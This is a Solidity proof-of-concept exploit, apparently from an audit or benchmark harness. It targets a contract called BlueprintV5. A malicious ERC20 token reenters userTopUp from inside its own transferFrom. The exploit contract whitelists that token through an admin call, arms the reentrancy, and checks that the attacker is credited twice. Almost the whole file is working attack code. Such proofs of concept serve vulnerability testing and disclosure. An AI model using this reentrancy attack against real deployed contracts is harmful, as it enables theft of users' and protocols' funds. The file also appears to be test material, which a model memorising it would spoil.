// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract ReentrantToken_256_L09_r1 {
    BlueprintV5 public bp;
    uint256 public reenterAmt;
    bool public armed;
    bool public reentered;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    function arm(BlueprintV5 _bp, uint256 _amt) external {
        bp = _bp;
        reenterAmt = _amt;
        armed = true;
    }

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
        totalSupply += amt;
    }

    function selfApprove(address spender, uint256 amt) external {
        allowance[address(this)][spender] = amt;
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        if (armed && !reentered) {
            reentered = true;
            bp.userTopUp(address(this), reenterAmt);
        }
        return true;
    }
}

contract Exploit_256_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_extra_approval", 1);

        ReentrantToken_256_L09_r1 tok = new ReentrantToken_256_L09_r1();
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(tok));

        // admin adds the malicious token as an accepted payment token
        blueprint.addPaymentAddress(address(tok));
        blueprint.setCreateAgentTokenCost(address(tok), 100e18);

        // attacker funds self and token contract, approves protocol
        tok.mint(attacker, 1000e18);
        tok.mint(address(tok), 1000e18);
        tok.selfApprove(address(blueprint), type(uint256).max);
        vm.prank(attacker);
        tok.approve(address(blueprint), type(uint256).max);

        // arm reentrancy during transferFrom
        tok.arm(blueprint, 100e18);

        // attacker triggers userTopUp
        vm.prank(attacker);
        blueprint.userTopUp(address(tok), 100e18);

        // harmful outcome: attacker should be double-credited if reentrancy is exploitable
        uint256 credited = blueprint.userTopUpMp(attacker, address(tok));
        assertGt(credited, 100e18, "no double credit from reentrancy");
    }
}
